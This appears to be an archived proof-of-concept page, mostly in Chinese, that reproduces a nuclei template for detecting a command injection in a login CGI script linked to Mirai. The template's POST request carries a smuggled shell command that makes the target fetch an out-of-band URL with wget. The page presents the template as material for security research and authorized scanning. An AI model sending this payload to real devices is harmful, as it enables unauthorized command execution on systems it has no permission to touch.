---
title: 'mirai-unknown-rce: Mirai - Remote Command Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Mirai
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mirai-unknown-rce.yaml
biupoc_url: https://poc.biu.life/ti/eHnJDXaoxpY6IuJYEpoKjaK3TQtrlZmzmHK_eWqWxPc-e1zAOUPDt-Y_57o8OH_dtgjTHq1bvncPmGFlyIMlu-t7yENpS-q7lw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/mirai-unknown-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
- https://github.com/projectdiscovery/nuclei-templates/commits
- https://www.bleepingcomputer.com/news/security/new-mirai-campaign-exploits-rce-flaw-in-eol-d-link-routers/
- https://unit42.paloaltonetworks.com/mirai-variant-iot-vulnerabilities/
- https://www.fortinet.com/blog/threat-research/the-ghosts-of-mirai
- https://securityaffairs.com/190974/malware/nexcorium-mirai-variant-exploits-tbk-dvr-flaw-to-launch-ddos-attacks.html
- https://www.akamai.com/blog/security-research/botnets-flaw-mirai-spreads-through-wazuh-vulnerability
- https://www.helpnetsecurity.com/2026/04/22/new-mirai-variants-target-routers-and-dvrs-via-old-flaws/
- https://unit42.paloaltonetworks.com/new-mirai-variant-adds-8-new-exploits-targets-additional-iot-devices/
---

# mirai-unknown-rce: Mirai - Remote Command Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eHnJDXaoxpY6IuJYEpoKjaK3TQtrlZmzmHK_eWqWxPc-e1zAOUPDt-Y_57o8OH_dtgjTHq1bvncPmGFlyIMlu-t7yENpS-q7lw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Mirai
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Mirai is susceptible to an unknown exploit that targets the login CGI script, where a key parameter is not properly sanitized leading to a command injection vulnerability.

## PoC

```yaml
id: mirai-unknown-rce

info:
  name: Mirai - Remote Command Injection
  author: gy741
  severity: critical
  description: |
    Mirai is susceptible to an unknown exploit that targets the login CGI script, where a key parameter is not properly sanitized leading to a command injection vulnerability.
  reference:
    - https://www.fortinet.com/blog/threat-research/the-ghosts-of-mirai
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: mirai,rce,oast,vuln

http:
  - raw:
      - |
        POST /cgi-bin/login.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        key=';`wget http://{{interactsh-url}}`;#

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 4a0a00473045022100f375bff2c3210b0091ae0b07284e744ceeff27d648258db049fdc2407317e0d10220198c59b3963f7f76ac4f56f5952a9d316ab9ffd750d5d5364eb58dd24fbed232:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mirai-unknown-rce-mirai-remote-command-injection.yaml`](../../pocs/2025/2025_mirai-unknown-rce-mirai-remote-command-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mirai-unknown-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/mirai-unknown-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
- https://github.com/projectdiscovery/nuclei-templates/commits
- https://www.bleepingcomputer.com/news/security/new-mirai-campaign-exploits-rce-flaw-in-eol-d-link-routers/
- https://unit42.paloaltonetworks.com/mirai-variant-iot-vulnerabilities/
- https://www.fortinet.com/blog/threat-research/the-ghosts-of-mirai
- https://securityaffairs.com/190974/malware/nexcorium-mirai-variant-exploits-tbk-dvr-flaw-to-launch-ddos-attacks.html
- https://www.akamai.com/blog/security-research/botnets-flaw-mirai-spreads-through-wazuh-vulnerability
- https://www.helpnetsecurity.com/2026/04/22/new-mirai-variants-target-routers-and-dvrs-via-old-flaws/
- https://unit42.paloaltonetworks.com/new-mirai-variant-adds-8-new-exploits-targets-additional-iot-devices/
